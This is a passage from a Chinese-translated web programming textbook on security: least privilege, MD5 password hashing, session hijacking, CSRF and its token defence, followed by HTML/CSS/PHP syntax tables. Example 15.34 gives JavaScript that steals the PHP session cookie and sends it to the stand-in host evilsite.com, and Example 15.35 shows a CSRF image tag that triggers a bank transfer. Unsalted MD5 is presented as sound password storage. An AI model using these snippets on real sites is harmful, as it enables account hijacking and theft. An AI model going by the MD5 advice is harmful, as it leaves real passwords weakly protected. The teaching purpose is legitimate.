例如，如果我们想阻止默认用户 jessica 触碰我们数据库的 users 表，我们可以拒绝该用户对该表的所有权限。如果我们有另一个名为 logs 的表存储敏感日志文件，我们可以拒绝 jessica 对该表进行修改的能力。执行此操作的命令如示例 15.32 所示。被赋予最低可能权限级别的用户账户有时被称为最小权限用户账户（LUA）。

```
DENY * ON world.users TO jessica;
DENY INSERT,UPDATE,DELETE ON world.logs TO jessica;
```

### 示例 15.32 限制对 MySQL 用户的访问

遵循最小权限原则是减少应用程序攻击面并确保任何潜在成功攻击造成的损害最小化的强制性部分。当安全以多层形式存在时最为强大，数据库访问限制是安全系统中的重要层。

## 加密/哈希密码

从本章可以看出，任何时候网站管理包含用户密码等敏感数据的数据库都是有风险的。本章描述的措施对防止 SQL 注入攻击是有效的，但必须在整个网站代码中仔细且一致地应用。只需一个 SQL 注入漏洞或缺陷，攻击者就可以窃取你的整个数据库及其中的所有密码。

降低这种风险的常见做法是永远不要将密码作为明文字符串存储在数据库中。相反，我们将使用一个名为 md5 的 PHP 函数，它使用 MD5 加密哈希算法将任何文本字符串转换为较短的 128 位“哈希”字符串。我们将利用 MD5 是单向算法这一有用事实；也就是说，将给定的明文字符串转换为其 MD5 加密哈希版本很容易，但从给定的 MD5 加密哈希字符串反向查找生成它的原始明文却很难。

我们将通过存储对应的 MD5 哈希字符串来在数据库表中存储密码，这些字符串本质上是乱码。但存储密码的 MD5 哈希足以检查密码是否正确；当有人尝试登录时，我们可以简单地获取他们提交的密码，计算其 MD5 哈希，并查看它是否与我们在数据库中存储的 MD5 哈希匹配。如果匹配，它们必定来自同一个原始明文密码，因此授予访问权限。现在，如果攻击者窃取了我们数据库的内容，他/她得到的将只是乱码形式的 MD5 哈希，这不会让攻击者轻易找出原始密码。

在我们之前的示例中，我们提到过一个 simpsons 数据库，其中包含用户名和密码信息的 students 表。密码之前是作为明文字符串存储的。让我们修改此表，使其改为存储相同密码字符串的 MD5 哈希版本。当新用户注册时，我们不再添加类似 (123, "Bart", "bart@fox.com", "bartman") 的内容，而是添加 (123, "Bart", "bart@fox.com", md5("bartman"))。表 15.9 显示了新的数据库表。

| id | 姓名 | 电子邮件 | 密码 |
|---|---|---|---|
| 123 | Bart | bart@fox.com | ~~bartman~~ 9e671a46de6767878903fb4fce8cd56d0 |
| 456 | Milhouse | milhouse@fox.com | ~~fallout~~ fd1f9b752d7093224422fdb6ac5662f6 |
| 888 | Lisa | lisa@fox.com | ~~vegan~~ 792fec82e3a0dcee1817f9dbfaf15333 |

### 表 15.9 带有密码哈希的修订后 students 表

示例 15.33 显示了用于检查上述表中密码正确性的假设 PHP 代码。该代码对用户提交的密码调用 md5 函数，并查看它是否与数据库表行中存储的作为密码的 MD5 哈希匹配。

```
# Returns TRUE if given password is correct password for given name.
# Uses MD5 hashed versions of passwords rather than plain text.
function is_password_correct($name, $password) {
    $db = new PDO("mysql:host=localhost;dbname=simpsons", "homer", "doughnut");
    $name = $db->quote($name);
    $rows = $db->query("SELECT password FROM students WHERE name = $name");
    $submitted_pw_hash = md5($password);
    if ($rows) {
        foreach ($rows as $row) { # only one row should match
            if ($submitted_pw_hash == $row["password"]) {
                return TRUE;
            }
        }
    }
    return FALSE; # user not found, or wrong password
}
```

### 示例 15.33 用于检查密码正确性的修订函数

## 自我检查

- 18. 什么编码错误会使网站易受 SQL 注入攻击？
- 19. 攻击者在进行 SQL 注入攻击时可以造成哪些类型的损害？
- 20. 服务器端库（如 PDO）如何帮助你防止 SQL 注入？
- 21. 什么是预处理语句，它如何使网站更能抵御 SQL 注入攻击？它比其他用于避免 SQL 注入的功能更好在哪里？
- 22. 数据库访问权限与易受 SQL 注入攻击之间有什么关系？如何修改此类权限以降低此类攻击的风险？





## 15.5 基于会话的攻击

在前一章中，我们讨论了如何使用 Cookie 和会话在客户端和服务器之间创建有状态的交互。会话对于记住用户登录数据尤其有用，以便已登录用户在整个会话期间都能与服务器保持已记住的连接。但是，如果攻击者能够访问您的会话，他可以利用它以您的名义执行恶意操作。在本节中，我们将讨论与会话安全相关的几个常见问题、可以执行的攻击以及预防这些攻击的方法。

### 15.5.1 会话劫持

请回顾，会话由服务器在创建会话时生成并发送到客户端的唯一会话 ID 编号组成。随后，会话 ID 在每个后续请求中通过 Cookie 在客户端和服务器之间来回传输。会话 ID 是用于确定客户端身份的完整标识符；服务器假设，任何能够携带该会话 ID 发出请求的人都必定是您本人。

称为会话劫持的攻击发生在攻击者能够获取您的会话 ID 时。一旦攻击者获得了 ID，他就可以自行发起页面请求，并将该 ID 随请求一起发送，网站将把攻击者视为您本人。这将允许攻击者执行各种恶意操作，从尴尬的（在您的 Facebook 墙上发表粗鲁消息）到财务上灾难性的（从您的银行账户转账）。

例如，假设名为 notsecure.com 的网站是用 PHP 编写的，攻击者知道这一点，并希望通过将会话 ID 传输到他自己的恶意网站 evilsite.com 来窃取用户的会话 ID。还假设您的网站像前面讨论的那样存在跨站脚本（XSS）漏洞。攻击者可以将一段 JavaScript 插入页面，以劫持您的会话 ID 并以以下方式将其发送给攻击者：

> **会话劫持**
> 一种攻击，其中用户的会话 ID 编号被泄露给攻击者，攻击者随后可以利用它来冒充该用户。

- 攻击者使用 XSS 将恶意 JS 代码插入 `http://notsecure.com/example.php`。
- 恶意 JS 代码在您下次查看该页面时在您的计算机上执行。
- 恶意 JS 代码检查您的 `document.cookie` 以查找 `PHPSESSID` Cookie 值。
- 恶意 JS 代码动态将一个 `img` 元素插入页面，其 `src` 属性为 `"http://evilsite.com/stealsessionid.php?id="` 加上您的会话 ID。
- 浏览器立即尝试使用 HTTP 请求获取此图像，从而访问该 URL。
- 攻击者的服务器现在可以记录该 URL 并记住您的会话 ID 是什么！

这一系列步骤利用了这样一个事实：虽然您无法从一个网站向另一个网站发起 Ajax 请求，但浏览器会很乐意跨域请求 CSS 和图像文件等资源。因此，如果攻击者能够导致浏览器从其恶意 Web 服务器请求一个“图像”，那么该请求的 URL 本身可以包含对攻击者有帮助的信息，例如特定的文件名或会话 ID。

示例 15.34 显示了一段示例 JavaScript，用于查找并返回用户的 PHP 会话 ID（如果有），然后尽可能将其传输给攻击者。我们这里不使用自己的 Cookie.js 库，因为推测攻击者希望向页面注入最少量的代码。

```
// Returns value of PHPSESSID cookie, if present; else null.
function getPhpSessionID() {
    var pairs = document.cookie.split(/[ ;]/); // ["a=b", "PHPSESSID=12345"]
    for (var i = 0; i < pairs.length; i++) {
        var pair = pairs[i].split(/=/); // ["PHPSESSID", "12345"]
        if (pair.length >= 2 && pair[0] == "PHPSESSID") {
            return pair[1];
        }
    }
    return null;
}
```

```
// Nabs the user's PHP session ID, if present, and inserts it into
// an img tag to cause it to be transmitted to my evil web site.
function transmitSessionID() {
    var sessID = getPhpSessionID();
    if (sessID) {
        // You're mine now!
        var img = document.createElement("img");
        img.src = "http://evilsite.com/stealsessionid.php?id=" + sessID;
        document.body.appendChild(img);
    }
}
```

示例 15.34 用于发现用户 PHP 会话 ID 的 JavaScript 代码

当然，避免此类恶作剧的主要方法之一是保护您的网站免受 XSS 等其他攻击。我们在这里提及会话劫持，主要是作为当跨站脚本在您的网站上发生时可能发生的不当行为的一种示例。

> **安全提示**
> 当您的网站涉及会话时，请使用安全的 HTTPS 连接。

另一个重要方法是确保会话 Cookie 在传输过程中不会被拦截，即使用 HTTPS 加密服务器和浏览器之间的流量。遗憾的是，许多网站并未这样做。由于 HTTPS 会给 Web 服务器带来性能开销，许多网站仅对网站的登录页面使用临时 HTTPS 加密，然后切换回常规 HTTP。但这意味着所有后续请求都会以明文发送用户的会话 Cookie，同一本地网络上的中间人攻击者可以看到它。

一位名叫 Eric Butler 的开发者发布了一个名为 Firesheep 的 Firefox 扩展（如图 15.9 所示），它使得在本地网络上监听和拦截任何连接到包括 Facebook 和 Twitter 在内的多个热门网站的人所发送的会话 Cookie 变得极其容易。该程序出奇地有效，因为许多人访问这些特定网站。您所要做的就是在可能有其他用户连接到 Facebook 或 Twitter 的区域（例如提供免费开放 WiFi 的公共咖啡馆）启动程序监听，然后您就能获得他们的会话 Cookie。这意味着该程序随后使您能够像那些其他用户一样使用 Facebook 或 Twitter。您可以查看或更改他们的用户个人资料数据；查看他们的帖子、好友和照片；或以他们的名义发布不需要的帖子。该程序在网络和媒体上引起了相当大的轰动，并帮助推动一些网站提供完全启用 HTTPS 的安全浏览模式。（我们建议，只要任何重要的会话使用网站为您提供此选择，您都应使用此类设置。）

![](img/b9238616310716971170a44e5b96fc70_634_0.png)

图 15.9 用于会话劫持的 Firesheep 扩展

## 15.5.2 跨站请求伪造 (CSRF)

过去几年中，一种名为跨站请求伪造的更复杂的会话攻击日益增多。该攻击利用会话 ID Cookie 在您的浏览器与特定 Web 服务器之间创建的隐式信任来欺骗您的浏览器。该攻击之所以得名，是因为它跨多个网站执行。也就是说，攻击者导致一个网站（恶意或不安全/受攻破的网站）在未经您同意的情况下，强迫您的浏览器向第二个网站发起 HTTP 请求。该 HTTP 请求被视为由您而非攻击者发出的操作，通常会产生有害的结果。

请回顾会话使用的基本信息流：一旦您获得会话 ID，它将在每个后续请求中由您的浏览器作为 Cookie 发送到 Web 服务器。即使您从服务器请求图像、CSS/JS 文件或其他资源，也会发送此会话 Cookie。会话 Cookie 和会话 ID 在服务器和客户端之间建立了一定的信任。当服务器收到带有您会话 Cookie 的 HTTP 请求时，它会假设该请求来自您，并相应地采取行动。

例如，如果您访问 http://mybank.com/ 并获得会话 ID 和 Cookie，那么您的浏览器向 unsecure.com 发出的任何未来 HTTP 请求都将包含该 Cookie。如果会话涉及用户登录和身份验证，则该网站正在使用您的会话 ID 来控制您执行的各种操作。在此情况下，银行使用会话中的信息来决定在进行转账时扣除哪个账户的资金。

> 跨站请求伪造
> 一种攻击，其中您的浏览器被诱骗以您的名义发出 HTTP 请求，该请求使用您的会话 Cookie 和凭据执行。

假设攻击者想要将资金从您的银行账户转移到另一个银行账户（例如他自己的账户）。攻击者调查了不安全的银行网站，并发现在线资金转账采用类似以下 URL 的请求形式：

```
http://mybank.com/transfer.php?amount=123.45&recipientID=42
```

（该 URL 显示为 HTTP GET 请求，但 POST 并不更安全。）

如果攻击者能够诱骗您单击指向上述 URL 的链接，资金将从您的账户转移到给定的其他账户。当然，如果您尚未登录银行（浏览器中尚未激活会话 Cookie），则该链接将无法工作，可能会将您重定向到登录页面或显示错误。攻击者只能希望您在该浏览器会话期间之前访问过 mybank.com 后，单击他/她的恶意链接。

但攻击比看起来更容易。攻击者无需诱骗您单击任何此类链接。只要攻击者能够诱骗您的浏览器出于任何原因向该 URL 发出 HTTP 请求，攻击就会成功。请记住，您的浏览器向 my-



bank.com 会随请求发送你的会话 cookie，因此会在银行的 Web 服务器上使用你的访问凭据执行。因此，与其在前一个转账链接上放置实际链接，不如让浏览器发起 HTTP 请求的简单方法是将其作为图片包含在页面中。

示例 15.35 展示了如何使用图片来执行跨站请求伪造。img 标签具有一个 src 属性，它指向的页面根本不是图片，而是一条从一个银行账户向另一个银行账户转账的指令。不过，浏览器并不确定这一点，因此它会愉快地请求该页面，并将其为 mybank.com 存储的会话 cookie 随请求一起发送。请求成功；服务器不知道你是请求该页面以将其显示为图片；它只是执行银行转账操作，并将生成的 HTML 页面发回给你。当这些 HTML 数据回到你的计算机时，浏览器会感到困惑，无法将其显示为图片。我会在图片位置显示某种错误或 "X" 图标。但我们的恶意代码无论如何都会将图片显示为 1x1 像素的大小，所以它只是一个你不太可能注意到的小点。（直到你收到下一份银行对账单，那就是另一回事了！）

```
<!DOCTYPE html>
<html>
<head>...</head>
<body>
<!-- If you visit this page and have a session with mybank.com, I win. -->
<img src="http://mybank.com/transfer.php?amount=123.45&recipientID=42"
alt="pwned" width="1" height="1" />
...
</body>
</html>
```

## 示例 15.35 带有恶意 CSRF 图片的网页

现在，如果我是攻击者，我该如何让毫无戒心的用户访问我精心制作的包含恶意图片请求的邪恶网页呢？很简单。攻击者只需要找到你经常访问的、存在另一个漏洞的网站，例如一个不对用户发布的消息进行 HTML 编码的 Web 消息论坛。攻击者可以发布一条包含上述 img 标签文本的帖子，下次你访问该页面时，该消息将在你的浏览器中显示，并且该 img 标签会被获取，从而导致不希望的银行转账发生。

从某种意义上说，CSRF 是一种与跨站脚本等其他攻击相反的攻击类型。在 XSS 中，攻击者将恶意内容注入网站，从而破坏其他用户对该网站内容的信任。在 CSRF 中，用户的浏览器被迫发出不需要的请求，破坏了服务器对用户及其背后身份的信任。

## 15.5.3 防御 CSRF

对于之前描述的此类 CSRF 攻击，两个网站都有责任。攻击者在其中发布包含其恶意 img 链接的消息的不安全 Web 论坛的开发者，本应正确地对所有用户帖子进行 HTML 编码。mybank.com 的开发者也有责任，因为他们将任何 HTTP 请求都视为可信，而不考虑其来源。

如果你是银行网站的所有者或开发者，你无法阻止外部所有 Web 消息论坛犯下诸如忘记 HTML 编码之类的安全错误。但你确实可以控制银行网站本身，幸运的是，作为 Web 开发者，你可以采取一些措施来使你的网站更能抵御 CSRF 攻击。

我们需要防止的主要问题是任意 HTTP 请求被误认为是真实请求的能力。但是，什么特征能区分此类请求呢？一个明显的区别是，源自 CSRF 攻击的请求来自我们自己的网站之外的网站。因此，一些开发者尝试通过检查一个名为 HTTP referer 头的特殊变量来防止 CSRF 攻击，该变量会在发送到你服务器的每个请求中随带。HTTP referer 是一个头变量，存储了用户在来到当前页面之前正在访问的网站名称。也就是说，如果网站 A 包含指向网站 B 的链接，那么浏览器对网站 B 的请求将包含网站 A 的页面 URL 作为其 referrer。在 PHP 中，你可以将 HTTP referer 头视为名为 $_SERVER["HTTP_REFERER"] 的全局变量（不幸的是拼写错误）。但不幸的是，并非所有浏览器都会发送 referer 头，而且可以伪造它，因此这不足以确保请求是真实的。

你可以采取的另一项有用措施是使用更短的会话。许多银行和其他敏感网站会在当前会话处于非活动状态很短时间（例如 5-10 分钟）后将其超时。当然，这不能阻止在该时间范围内执行的 CSRF 攻击，但它会缩短漏洞窗口。你不太可能在访问敏感网站（例如你的银行）后的几分钟内访问利用网站，而且当你到达恶意内容时，你的会话 cookie 很可能已经过期。然而，仅靠上述措施还不够。

### 使用唯一令牌阻止 CSRF

让我们来看看一种更可靠的挫败 CSRF 攻击的方法。考虑我们之前的银行转账示例，即试图伪造发往 mybank.com 上 transfer.php 的请求的示例。合法（非 CSRF）请求是如何发往该页面的呢？推测 mybank.com 上有一个在 transfer.php 之前的网页，是某种表单，要求用户输入要转账的金额和应发送到的账户等等。让我们称该页面为 pre-transfer.php。我们希望确保，唯一能合法地向转账页面发起请求的页面是 pre-transfer 页面。

实现此目的的巧妙方法是，每次获取 pre-transfer.php 时执行以下步骤：

- 想出某种独特且难以猜测的值（称为“令牌”）。
- 将令牌临时存储在用户的会话数据中作为会话变量。
- 将该令牌作为隐藏表单输入值嵌入到该用户的 pre-transfer.php 副本中，以便在用户发起转账时发送到服务器。
- 一旦 HTTP 请求到达 transfer.php，检查发送的查询参数，以确保请求中的令牌与保存在用户会话中的令牌匹配。

上述方法可能看起来有点绕且令人困惑。我们在做什么，以及这如何防御 CSRF 攻击呢？其思路是，在用户的会话 ID 之上创建一段我们称之为“令牌”的第二段信息，它比会话 cookie 本身更小、更短暂。虽然会话 cookie 在用户浏览器打开期间会持续多个请求，但这个临时令牌仅在一次表单提交期间存在，随后即被丢弃。我们的 transfer.php 页面可以拒绝任何未将正确令牌作为其表单查询参数之一提交的请求。

攻击者无法知道令牌是什么，因此无法构造包含令牌的 URL。与攻击者可以诱骗我们的浏览器在我们不知情的情况下发送的会话 cookie 不同，除非浏览器实际上正在查看 pre-transfer.php，否则它不会知道这个临时令牌。

**安全提示**
将唯一令牌插入表单中，以帮助防止 CSRF 攻击。

示例 15.36 展示了 pre-transfer.php 表单的部分代码。该代码使用两个 PHP 函数的组合为当前用户的表单生成一个唯一令牌：uniqid，它基于当前时间随机生成一个相当唯一的 ID 字符串；以及 md5，即本章之前展示过的使用 MD5 加密算法对给定字符串生成“哈希”的函数。当这两个函数一起使用时，它们会创建一个令牌字符串，该字符串基本上保证对访问我们网站的每个用户都是唯一的。这将使攻击者几乎不可能猜到这些令牌，如果这些令牌被用于防止 CSRF 攻击，这一点非常重要。请注意，该代码还将令牌的值存储到 $_SESSION 全局数组中，以便稍后检查。

```
<?php
$token = md5(uniqid(rand(), TRUE)); # generate unique ID token for this user
$_SESSION["token"] = $token;
?>
<form action="transfer.php" method="post">
...
<input type="hidden" name="token" value="<?= $token ?>" />
...
<input type="submit" value="Make Transfer" />
</form>
```

## 示例 15.36 带有唯一 ID 令牌的 pre-transfer.php PHP 代码

示例 15.37 显示了 transfer.php 目标页面的初始代码。如果用户通过 pre-transfer.php 正确地发起转账，那么表单将包含名为 token 的隐藏查询参数，其中包含令牌的值；并且用户的会话数据中也将包含令牌值。我们可以比较这些值，以确保表单提交是真实的。相比之下，由 CSRF 攻击发起的银行转账请求不会直接经过 pre-transfer.php，因此它没有任何手段来创建或猜测这样的令牌。

```
<?php
if (!isset($_POST["token"]) || !isset($_SESSION["token"]) ||
    $_POST["token"] != $_SESSION["token"]) {
    # form POST does not contain proper ID token; invalid request
    # (your actual error message would likely be more verbose than this)
    print "Error: Your session is invalid. Transfer not performed.";
    die();
} else {
    unset($_SESSION["token"]); # throw away temporary token
    # process form; make transfer ...
}
?>
```

## 示例 15.37 用于检查 ID 令牌的 transfer.php PHP 代码

以这种方式在每个敏感 Web 表单中嵌入唯一令牌既棘手又麻烦。因此，许多高级 Web 开发框架提供了功能，帮助自动将此类令牌嵌入到你网站的表单中，从而使实现 CSRF 防护变得容易得多。

表 15.10 总结了本节中用于生成伪随机大部分唯一令牌 ID 字符串的两个新 PHP 函数。

| PHP 函数 | 描述 |
|---|---|
| md5(text) | 使用 MD5 算法计算并返回给定字符串的加密 128 位“哈希” |
| uniqid(prefix, moreUnique) | 返回一个以给定前缀开头且基于当前时间的半唯一 ID 字符串，例如 "4b3403665fea6"。如果 moreUnique 为 TRUE，则会努力使 ID 更加唯一 |

## 表 15.10 用于生成唯一 ID 和 MD5 哈希的 PHP 函数





## 自我检查

- 23. 攻击者在进行会话劫持时试图获取哪些信息？
- 24. 会话劫持与跨站脚本（XSS）等漏洞有何关系？
- 25. 开发者可以采取哪两种方式使网站更安全以防范会话劫持？
- 26. Firesheep扩展利用什么网站漏洞来执行其劫持？
- 27. 跨站请求伪造（CSRF）中的“跨站”方面是什么？
- 28. 攻击者如何在用户没有任何显式操作的情况下诱导用户的浏览器发起CSRF？
- 29. 保护特定页面免受CSRF漏洞影响的方法是什么？必须向页面添加哪些信息，这些信息为何有帮助？

## 章节总结

- 所有公共网站都面临攻击，必须加以防范。
- 攻击者的目标包括读取或修改私有数据、篡改网站、伪造身份、传播病毒和恶意软件、牟取经济利益，或导致网站关闭。
- 攻击者会检查网站的许多部分以寻找漏洞，例如URL、页面源代码、查询参数、表单、网络和Ajax请求以及错误消息。
- 许多攻击针对用户输入，例如提交表单时发送的查询参数。
- 代码注入是指将恶意程序代码插入网页，并导致该代码违背网站开发者或用户意愿执行的行为。
- 跨站脚本（XSS）是指攻击者将JavaScript代码插入页面，该代码随后在用户的浏览器中执行。可通过对插入页面的任何用户输入进行编码来防止。
- 输入验证是确保从用户发送到网站的信息格式正确的过程。验证可以在客户端Web浏览器和/或Web服务器上执行。服务器端验证是必要的，因为客户端浏览器是不可信的。
- 正则表达式描述字符模式。可以使用它们为各种输入指定格式，以便代码可以测试给定的用户输入是否有效或无效。正则表达式在HTML、PHP、JavaScript和许多其他语言中受支持。
- SQL注入是指攻击者将恶意SQL命令插入在Web服务器上执行的数据库查询中。可以通过对插入查询的用户输入进行引号或编码，或使用对这类修改具有抵抗力的SQL预处理语句来防止。
- 许多攻击针对会话。例如，会话劫持是指攻击者能够发现您的会话ID号，并未经您的许可代表您采取行动。
- 跨站请求伪造（CSRF）是指攻击者诱导您的浏览器向您已有会话Cookie的网站发起恶意请求。可以通过在各种Web请求中嵌入唯一令牌来识别请求的来源，从而防止CSRF。

## 参考文献

- A List Apart，面向未来的表单验证：
  http://www.alistapart.com/articles/forward-thinking-form-validation/
- PHP正则表达式语法：
  http://www.php.net/manual/en/reference.pcre.pattern.syntax.php
- W3安全常见问题解答：
  http://www.w3.org/Security/faq/
- PHP安全联盟指南：
  http://phpsec.org/projects/guide/
- Firesheep扩展：
  http://codebutler.com/firesheep
- JSON和浏览器安全：
  http://yuiblog.com/blog/2007/04/10/JSON-and-browser-security/

# 附录A 语法参考

### HTML

### 页面结构

```
<!DOCTYPE html>
<html>
<head>
    information about the page
    links to CSS, JavaScript, etc. files
</head>

<body>
    page contents
</body>
</html>
```

### 标签语法

```
<element attribute="value" attribute="value">
    content
</element>

<!-- a self-closing tag -->
<element attribute="value" attribute="value" />
```

### HTML5标签参考（部分）

| Tag Example | Description |
|---|---|
| `<!-- comments -->` | 注释（可出现在head或body中） |
| `<a href="url"> content </a>` | （内联）锚；链接 |
| `<abbr title="term">text</abbr>` | （内联）缩写词 |
| `<audio src="url"> text </audio>` | （块级）音频片段；其他属性：autoplay, controls, loop |
| `<blockquote> <p> content </p> ... </blockquote>` | （块级）块级引用 |
| `<br />` | （内联）换行 |
| `<code> content </code>` | （内联）计算机代码（等宽字体） |
| `<datalist> <option> choice 1 </option> <option> choice 2 </option> </datalist>` | （块级）自动完成数据列表 |
| `<del> content </del>` | （内联）删除文本 |
| `<div> content </div>` | （块级）页面的各种块级部分；HTML5替代：article, aside, figure, footer, header, nav, output, section |
| `<dl> <dt> term 1 </dt> <dd> description 1 </dd> <dt> term 2 </dt> <dd> description 2 </dd> </dl>` | （块级）定义列表（dl）；术语（dt）；描述（dd） |
| `<em> content </em>` | （内联）强调；通常为斜体 |
| `<fieldset> <legend> text </legend> content </fieldset>` | （块级）一组表单字段 |
| `<form action="url" method="get or post"> content </form>` | （块级）HTML表单 |
| `<h1> content </h1> <h2> content </h2> ... <h6> content </h6>` | （块级）标题 |
| `<hr />` | （内联）水平线 |
| `<img src="url" alt="desc" />` | （内联）图像 |
| `<input type="type" name="name" ... />` | （内联）表单输入控件；type可以是text, submit, checkbox, radio, file, hidden，... 其他属性：checked, size, maxlength, disabled, readonly，... |
| `<ins> content </ins>` | （内联）插入文本 |
| `<label> content </label>` | （内联）表单控件周围的可点击文本标签 |
| `<link href="url" type="MIME type" rel="description" />` | （head）链接到附加到此页面的其他文件，如CSS样式表、收藏夹图标等 |
| `<meta attribute="value" ... />` | （head）关于页面的元数据 |
| `<meter min="value" max="value" value="value"></meter>` | （内联）数据条 |
| `<ol> <li> content </li> ... </ol>` | （块级）有序列表（ol）；无序列表（ul）；列表项（li） |
| `<p> content </p>` | （块级）段落 |
| `<pre> content </pre>` | （块级）预格式化文本；保留空白 |
| `<q> content </q>` | （内联）内联引用 |
| `<script type="text/javascript" src="url"></script>` | （head）链接到JavaScript代码文件 |
| `<select> <option> content </option> ... </select>` | （内联）下拉选择框（select）；框内的选项（option）；一组带标签的选项（optgroup）；属性：size, multiple, selected |
| `<span> content </span>` | （内联）给定块级元素内的内容部分 |
| `<strong> content </strong>` | （内联）强强调；通常为粗体 |
| `<table> <caption> text </caption> ... </table> <colgroup span="columns"> <col attributes /> </colgroup> <tr> <th> heading 1 </th> <th> heading 2 </th> </tr> <tr> <td> cell 1 </td> <td> cell 2 </td> </tr> ... </table>` | （块级）数据表（table）；表格描述（caption）；列信息（colgroup / col）；表格行（tr）；标题（th）；单元格（td） |
| `<textarea rows="num" cols="num"> initial text </textarea>` | （内联）多行文本输入框 |
| `<title> text </title>` | （head）页面标题；出现在浏览器标题栏中 |
| `<video src="url"> text </video>` | （块级）视频片段；其他属性：autoplay, controls, height, loop, muted, width |

### CSS

### 选择器语法

```
selector1, selector2, ..., selectorN {
  property: value;
  property: value;
  ...
  property: value;
}
```

### 盒模型

![](img/b9238616310716971170a44e5b96fc70_644_0.png)

### 伪类

| CSS pseudo-class | Description |
| :--- | :--- |
| :visited, :link | 以前点击过或未点击过的链接 |
| :active | 用户正在与之交互的元素 |
| :checked | 当前被选中的复选框 |
| :enabled, :disabled | 当前在屏幕上启用或禁用的元素 |
| :focus | 当前具有用户输入焦点的元素 |
| :hover | 鼠标指针位于其上方的元素 |
| :nth-child(expr), :nth-of-type(expr), :first-child, :last-child, :nth-child, :last-child | 针对给定元素的特定子元素 |
| :not(selector) | 所有*不*匹配给定CSS选择器的元素 |
| ::first-letter | 元素内文本的第一个非空格字符 |
| ::first-line | 元素内文本的第一行 |





## CSS3 属性参考（部分）

| CSS 属性 | 描述 | 值 |
| :--- | :--- | :--- |
| background | 所有背景值 | 颜色, URL, 位置, 大小, ... |
| background-color | 元素的背景颜色 | 颜色（名称、RGB 或十六进制） |
| background-image | 背景中的图像 | url（图像 URL） |
| background-position | 背景图像的位置 | x/y 为 top, bottom, left, right, center, 或大小（px, pt, %, em） |
| background-size | 背景图像的缩放 | 大小（px, pt, %, em）, cover, contain |
| background-repeat | 图像是否应重复 | repeat（默认）, repeat-x, repeat-y, 或 no-repeat |
| background-attachment | 图像是否滚动 | scroll（默认）, fixed |
| border | 所有边框的所有属性 | ... |
| border-color, border-width, border-style | 所有四个边框的属性 | ... |
| border-bottom, border-left, border-right, border-top | 单个边框的所有属性 | ... |
| border-bottom-color, border-left-style, ... | 特定边侧的特定边框属性 | ... |
| border-collapse | 设置表格边框是合并为单个边框还是分离（默认） | separate（默认）或 collapse |
| border-radius | 圆角边框 | 大小（px, pt, em） |
| box-shadow | 元素下方的投影阴影 | 阴影水平和垂直偏移的两个大小（px, pt, em, %），第三个大小为模糊大小，后跟可选颜色和可选 inset 用于内部阴影 |
| caption-side | 表格标题的位置 | top（默认）, bottom, left, right |
| color | 前景（文本）颜色 | 颜色（名称、RGB 或十六进制） |
| column-count | 要使用的列数 | 整数 |
| column-fill | 如何选择列大小 | balance（默认）, auto |
| column-gap | 列之间的间距 | 大小（px, pt, %, em） |
| column-rule | 列之间的垂直线 | 宽度, 样式, 颜色（类似边框） |
| column-span | 元素跨越多列 | 1（默认）或 all |
| column-width | 每列的宽度 | 大小（px, pt, %, em） |
| clear | 将此元素移至先前浮动元素下方 | left, right, both, none（默认） |
| cursor | 要使用的鼠标光标 | auto（默认）, crosshair, move, pointer, progress, wait, ... |
| display | 元素的布局方式 | block, inline, none, ... |
| @font-face | 在页面中嵌入字体 | @font-face { font-family: "name"; src: url(URL); format("format"); } |
| font | 设置所有字体属性 | 样式 粗细 大小 字体系列 |
| font-family | 要使用的字体名称 | 例如 "Courier New" 这样的名称 |
| font-size | 要显示的文本大小 | 单位值, 百分比, 命名值 |
| font-style | 是否斜体 | normal（默认）, italic, oblique |
| font-weight | 是否加粗 | normal（默认）, bold, bolder, ... |
| font-variant | 将小写显示为大写 | normal（默认）, small-caps |
| height | 元素内容的高度 | 大小（px, pt, %, em） |
| letter-spacing | 字母之间的水平间距 | 大小（px, pt, %, em） |
| line-height | 每行的垂直大小 | 大小（px, pt, %, em） |
| list-style | 设置所有列表样式属性 | 图像, 位置, 类型, ... |
| list-style-image | 列表项项目符号的图像 | url(url) |
| list-style-position | 列表项项目符号的位置 | outside（默认）, inside |
| list-style-type | 列表中项目符号或编号的样式 | none, disc, circle, decimal, lower-roman, upper-roman, lower-alpha, upper-alpha, lower-greek, hebrew, armenian, ... |
| margin | 四边的外边距 | 大小（px, pt, %, em） |
| margin-bottom, margin-left, margin-right, margin-top | 特定边的外边距 | 大小（px, pt, %, em） |
| max-width, max-height, min-width, min-height | 元素的最小/最大大小 | 大小（px, pt, %, em） |
| opacity | 元素透明度 | 0.0（透明）到 1.0 之间的实数 |
| overflow | 如果元素内容大于元素时的操作 | visible（默认）, hidden, scroll, auto |
| padding | 四边的内边距 | 大小（px, pt, %, em） |
| padding-bottom, padding-left, padding-right, padding-top | 特定边的内边距 | 大小（px, pt, %, em） |
| position | 元素在页面上的位置 | relative, absolute, fixed |
| text-align | 文本水平对齐 | left, center, right, justify |
| text-decoration | 下划线等 | underline, overline, line-through, blink, none |
| text-indent | 首行缩进 | 大小（px, pt, %, em） |
| text-overflow | 如何处理过长文本 | clip, ellipsis, ellipsis-word |
| text-shadow | 文本旁的“投影阴影” | 两个距离（px, pt, %, em）加上可选阴影颜色 |
| text-transform | 修改文本大小写 | capitalize, uppercase, lowercase |
| text-wrap | 文本行如何换行 | normal（默认）, none, unrestricted, suppress |
| top, bottom, left, right | 元素边缘的偏移量 | px, pt, em 或 % 的大小 |
| vertical-align | 内联元素的垂直对齐 | baseline（默认）, top, middle, bottom, sub, super, text-top, text-bottom, 或大小值或 % |
| visibility | 内容是否可见 | visible（默认）或 hidden |
| white-space | 浏览器如何显示空格 | normal（默认）, nowrap, pre, pre-line, pre-wrap |
| word-spacing | 单词之间的水平间距 | 大小（px, pt, %, em） |
| width | 元素内容的宽度 | 大小（px, pt, %, em） |
| z-index | 三维排序 | auto（默认）或整数 |

## PHP

### 类型

| 类型 | 描述 | 示例 |
| :--- | :--- | :--- |
| int | 整数 | 42, -17 |
| float 即 double | 实数 | 3.14, 2.4e-6 |
| boolean 即 bool | 逻辑值 | TRUE, FALSE |
| string | 文本字符串 | "Hello there", 'how are you' |
| array | 基于 0 的元素索引列表 | |
| object | 状态和行为的封装 | |
| NULL | 对象的缺失 | |

### 数学

| 属性/函数 | 描述 |
| :--- | :--- |
| M_PI | π, 3.14159265..., 圆周长与直径之比 |
| M_E | e, 2.7182818..., 自然对数的底数 |
| M_LN2 | log<sub>e</sub> 2, 或 0.693147... |
| abs(n) | 绝对值 |
| ceil(n), floor(n) | 向上取整（进位）和向下取整（舍位） |
| cos(a), sin(a), tan(a) | 给定角度（弧度）的余弦、正弦、正切 |
| log(n), log10(n) | 自然对数（或任意底数的对数）和以 10 为底的对数 |
